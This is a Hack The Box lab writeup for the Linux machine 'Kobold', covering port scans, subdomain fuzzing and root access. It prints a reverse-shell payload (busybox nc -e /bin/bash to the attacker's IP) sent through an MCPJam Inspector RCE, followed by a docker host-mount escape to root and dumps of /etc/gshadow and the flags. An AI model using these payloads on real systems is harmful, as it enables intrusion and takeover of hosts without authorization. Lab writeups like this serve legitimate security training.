---
title: "HTB Kobold: Linux Machine Writeup"
date: 2026-03-28 00:00:00 +0530
categories: [Walkthroughs]
target_type: Machine
os: Linux
difficulty: Easy
tags: [htb, linux, walkthrough, privilege-escalation, cve-2026-23744, mcpjam, mcp-inspector, docker-escape, mcp, golang, ssh, nmap, rustscan, subdomain-enumeration]
description: "HTB Kobold Linux machine writeup: enumeration, MCPJam Inspector CVE-2026-23744 RCE via /api/mcp/connect, docker group privilege escalation, and docker escape to root."
image:
  path: /assets/img/posts/htb-kobold/cover.png
  alt: HTB Kobold cover image
---

> Machine: [Kobold](https://app.hackthebox.com/machines/Kobold) (HTB Linux)
> Notion: [Kobold](https://app.notion.com/p/331ce541ac89806b91a6e6d1528821c5)

## Difficulty: Easy

## Enumeration

### rustscan

```text
rustscan -a 10.129.10.14 -- -sVC -T4 -A
```

```text
Open 10.129.10.14:22
Open 10.129.10.14:80
Open 10.129.10.14:443
Open 10.129.10.14:3552
```

### nmap

```text
PORT     STATE SERVICE  REASON         VERSION
22/tcp   open  ssh      syn-ack ttl 63 OpenSSH 9.6p1 Ubuntu 3ubuntu13.15 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 8c:45:12:36:03:61:de:0f:0b:2b:c3:9b:2a:92:59:a1 (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBDyfTq7atQNY2qg78Nt+Q/rowZnmsZ0+vG+FraL750n57MCUNo0a/hw/Df2XfLKPUGiVIVYmQTraVft8Xv2AjYk=
|   256 d2:3c:bf:ed:55:4a:52:13:b5:34:d2:fb:8f:e4:93:bd (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIHDfvijaU/WiU8D/im7cOg8k4NeAOUgCHq16HhCbmZcI
80/tcp   open  http     syn-ack ttl 63 nginx 1.24.0 (Ubuntu)
| http-methods:
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-title: Did not follow redirect to https://kobold.htb/
|_http-server-header: nginx/1.24.0 (Ubuntu)
443/tcp  open  ssl/http syn-ack ttl 63 nginx 1.24.0 (Ubuntu)
| http-methods:
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-title: Did not follow redirect to https://kobold.htb/
|_http-title: Did not follow redirect to https://kobold.htb/
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=kobold.htb
| Subject Alternative Name: DNS:kobold.htb, DNS:*.kobold.htb
| Issuer: commonName=kobold.htb
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-03-15T15:08:55
| Not valid after:  2125-02-19T15:08:55
| MD5:   c49e:c4d5:d4a0:e473:00bc:8df8:cc00:98ac
| SHA-1: a231:1d00:d15b:2007:eff5:957d:0561:265a:bb90:6906
3552/tcp open  http     syn-ack ttl 63 Golang net/http server
|_http-favicon: Unknown favicon MD5: F9C2482A3FE92BDB5276156F46E0D292
| http-methods:
|_  Supported Methods: GET HEAD POST OPTIONS
| fingerprint-strings:
|   GenericLines:
|     HTTP/1.1 400 Bad Request
|     Content-Type: text/plain; charset=utf-8
|     Connection: close
|     Request
|   GetRequest:
|     HTTP/1.0 200 OK
|     Accept-Ranges: bytes
|     Cache-Control: no-cache, no-store, must-revalidate
|     Content-Length: 2081
|     Content-Type: text/html; charset=utf-8
|     Expires: 0
|     Pragma: no-cache
|     Date: Sat, 28 Mar 2026 10:14:18 GMT
|     <!doctype html>
|     <html lang="%lang%">
|     <head>
|     <meta charset="utf-8" />
|     <meta http-equiv="Cache-Control" content="no-cache, no-store, must-revalidate" />
|     <meta http-equiv="Pragma" content="no-cache" />
|     <meta http-equiv="Expires" content="0" />
|     <link rel="icon" href="/api/app-images/favicon" />
|     <meta name="viewport" content="width=device-width, initial-scale=1, maximum-scale=1, viewport-fit=cover" />
|     <link rel="manifest" href="/app.webmanifest" />
|     <meta name="theme-color" content="oklch(1 0 0)" media="(prefers-color-scheme: light)" />
|     <meta name="theme-color" content="oklch(0.141 0.005 285.823)" media="(prefers-color-scheme: dark)" />
|     <link rel="modu
|   HTTPOptions:
|     HTTP/1.0 200 OK
|     Accept-Ranges: bytes
|     Cache-Control: no-cache, no-store, must-revalidate
|     Content-Length: 2081
|     Content-Type: text/html; charset=utf-8
|     Expires: 0
|     Pragma: no-cache
|     Date: Sat, 28 Mar 2026 10:14:20 GMT
|     <!doctype html>
|     <html lang="%lang%">
|     <head>
|     <meta charset="utf-8" />
|     <meta http-equiv="Cache-Control" content="no-cache, no-store, must-revalidate" />
|     <meta http-equiv="Pragma" content="no-cache" />
|     <meta http-equiv="Expires" content="0" />
|     <link rel="icon" href="/api/app-images/favicon" />
|     <meta name="viewport" content="width=device-width, initial-scale=1, maximum-scale=1, viewport-fit=cover" />
|     <link rel="manifest" href="/app.webmanifest" />
|     <meta name="theme-color" content="oklch(1 0 0)" media="(prefers-color-scheme: light)" />
|     <meta name="theme-color" content="oklch(0.141 0.005 285.823)" media="(prefers-color-scheme: dark)" />
|_    <link rel="modu
|_http-title: Site doesn't have a title (text/html; charset=utf-8).
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port3552-TCP:V=7.95%I=7%D=3/28%Time=69C7A9F8%P=x86_64-pc-linux-gnu%r(Ge
SF:nericLines,67,"HTTP/1\.1\x20400\x20Bad\x20Request\r\nContent-Type:\x20t
SF:ext/plain;\x20charset=utf-8\r\nConnection:\x20close\r\n\r\n400\x20Bad\x
SF:20Request")%r(GetRequest,8FF,"HTTP/1\.0\x20200\x20OK\r\nAccept-Ranges:\
SF:x20bytes\r\nCache-Control:\x20no-cache,\x20no-store,\x20must-revalidate
SF:\r\nContent-Length:\x202081\r\nContent-Type:\x20text/html;\x20charset=u
SF:tf-8\r\nExpires:\x200\r\nPragma:\x20no-cache\r\nDate:\x20Sat,\x2028\x20
SF:Mar\x202026\x2010:14:18\x20GMT\r\n\r\n<!doctype\x20html>\n<html\x20lang
SF:\"=%lang%\">\n\t<head>\n\t\t<meta\x20charset=\"utf-8\"\x20/>\n\t\t<meta
SF:\x20http-equiv=\"Cache-Control\"\x20content=\"no-cache,\x20no-store,\x2
SF:0must-revalidate\"\x20/>\n\t\t<meta\x20http-equiv=\"Pragma\"\x20content
SF:\x20no-cache\"\x20/>\n\t\t<meta\x20http-equiv=\"Expires\"\x20content=\"0
SF:\"\x20/>\n\t\t<link\x20rel=\"icon\"\x20href=\"/api/app-images/favicon\"
SF:\x20/>\n\t\t<meta\x20name=\"viewport\"\x20content=\"width=device-width,
SF:\x20initial-scale=1,\x20maximum-scale=1,\x20viewport-fit=cover\"\x20/>\n
SF:\t\t<link\x20rel=\"manifest\"\x20href=\"/app\.webmanifest\"\x20/>\n\t\t
SF:<meta\x20name=\"theme-color\"\x20content=\"oklch\(1\x200\x200\)\"\x20m
SF:edia=\"\(prefers-color-scheme:\x20light\)\"\x20/>\n\t\t<meta\x20name=\"
SF:theme-color\"\x20content=\"oklch\(0\.141\x200\.005\x20285\.823\)\"\x20m
SF:edia=\"\(prefers-color-scheme:\x20dark\)\"\x20/>\n\t\t\n\t\t<link\x20re
SF:l=\"modu");
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, Linux 5.0 - 5.14, MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
TCP/IP fingerprint:
OS:SCAN(V=7.95%E=4%D=3/28%OT=22%CT=%CU=36043%PV=Y%DS=2%DC=T%G=N%TM=69C7AA24
OS:%P=x86_64-pc-linux-gnu)SEQ(SP=108%GCD=1%ISR=10B%TI=Z%CI=Z%II=I%TS=A)OPS(
OS:O1=M552ST11NW7%O2=M552ST11NW7%O3=M552NNT11NW7%O4=M552ST11NW7%O5=M552ST11
OS:NW7%O6=M552ST11)WIN(W1=FE88%W2=FE88%W3=FE88%W4=FE88%W5=FE88%W6=FE88)ECN(
OS:R=Y%DF=Y%T=40%W=FAF0%O=M552NNSNW7%CC=Y%Q=)T1(R=Y%DF=Y%T=40%S=O%A=S+%F=AS
OS:%RD=0%Q=)T2(R=N)T3(R=N)T4(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=0%Q=)T5(R=
OS:Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)T6(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=
OS:R%O=%RD=0%Q=)U1(R=Y%DF=N%T=40%IPL=164%UN=0%RIPL=G%RID=G%RIPCK=G%RUCK=G%R
OS:UD=G)IE(R=Y%DFI=N%T=40%CD=S)

Uptime guess: 10.111 days (since Wed Mar 18 13:05:09 2026)
Network Distance: 2 hops
TCP Sequence Prediction: Difficulty=264 (Good luck!)
IP ID Sequence Generation: All zeros
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

```

## PORT 80

![Kobold screenshot 1](/assets/img/posts/htb-kobold/kobold-01.png)

The main site redirects to HTTPS (kobold.htb) with a self-signed certificate covering kobold.htb and *.kobold.htb.

## Sub Domain Enum

```text
ffuf -u https://kobold.htb -w ~/SecLists/Discovery/DNS/subdomains-top1million-20000.txt -H 'Host:FUZZ.kobold.htb' -fs 154
```

```
mcp                     [Status: 200, Size: 466, Words: 57, Lines: 15, Duration: 252ms]
bin                     [Status: 200, Size: 24402, Words: 1218, Lines: 386, Duration: 271ms]
```

![Kobold screenshot 2](/assets/img/posts/htb-kobold/kobold-02.png)

![Kobold screenshot 3](/assets/img/posts/htb-kobold/kobold-03.png)

Two subdomains found:
- `mcp.kobold.htb` - MCPJam Inspector
- `bin.kobold.htb` - Binary repository

### mcp.kobold.htb: MCPJam Inspector (CVE-2026-23744)

The `mcp.kobold.htb` subdomain hosts **MCPJam Inspector**: a Model Context Protocol (MCP) inspector tool.

References:
- [GitHub Security Advisory GHSA-232v-j27c-5pp6](https://github.com/MCPJam/inspector/security/advisories/GHSA-232v-j27c-5pp6)
- [CVE-2026-23744](https://vulners.com/packetstorm/PACKETSTORM:217697)

The MCPJam Inspector has an RCE vulnerability (CVE-2026-23744) in the `/api/mcp/connect` endpoint. The endpoint accepts a `serverConfig` with a `command` and `args` that are executed without validation.



### Exploitation

```python
python3 cve.py -t https://mcp.kobold.htb -i 10.10.15.235 -p 4444
```

```text
MCPJam Inspector RCE (GHSA-232v-j27c-5pp6) - CVE-2026-23744

[+] Sending revshell to 10.10.15.235:4444 via https://mcp.kobold.htb/api/mcp/connect
[+] Payload: {"serverConfig": {"command": "busybox", "args": ["nc", "10.10.15.235", "4444", "-e", "/bin/bash"], "env": {}}, "serverId": "mcp_test_server"}
```

```bash
penelope -p 4444
# Got reverse shell as ben
```



## Initial Foothold: ben

```bash
penelope -p 4444
# Got reverse shell as ben
ben@kobold:~$ id
uid=1001(ben) gid=1001(ben) groups=1001(ben),37(operator)
```

```bash
ben@kobold:~$ cat user.txt
1aa2ae0b0e80e4d53e1ad23a679113e8
```

## Privilege Escalation: Docker Group Escape

### Enumeration as ben

```bash
ben@kobold:~$ id
uid=1001(ben) gid=1001(ben) groups=1001(ben),37(operator)
```

The user `ben` is in the `operator` group. Checking for docker:

```bash
ben@kobold:/tmp$ groupadd docker
groupadd: group 'docker' already exists
ben@kobold:/tmp$ newgrp docker
ben@kobold:/tmp$ docker images
REPOSITORY                    TAG       IMAGE ID       CREATED        SIZE
mysql                         latest    f66b7a288113   7 weeks ago    922MB
privatebin/nginx-fpm-alpine   2.0.2     f5f5564e6731   5 months ago   122MB
```

The user `ben` is effectively in the `docker` group (via `newgrp docker`). This allows Docker escape to root.

### Docker Escape to Root

```bash
ben@kobold:/tmp$ docker run -it --rm -v /:/mnt mysql chroot /mnt bash
root@5ac1974f688d:/# cd /root
root@5ac1974f688d:~# cat root.txt
5a35f20ed3800076e343ec01bb6d95d4
```

The docker escape works by mounting the host filesystem (`-v /:/mnt`) and chrooting into it.

```bash
root@5ac1974f688d:~# cat /etc/gshadow
# ... shows docker group has ben,alice
docker:!::ben,alice
```

PWNED!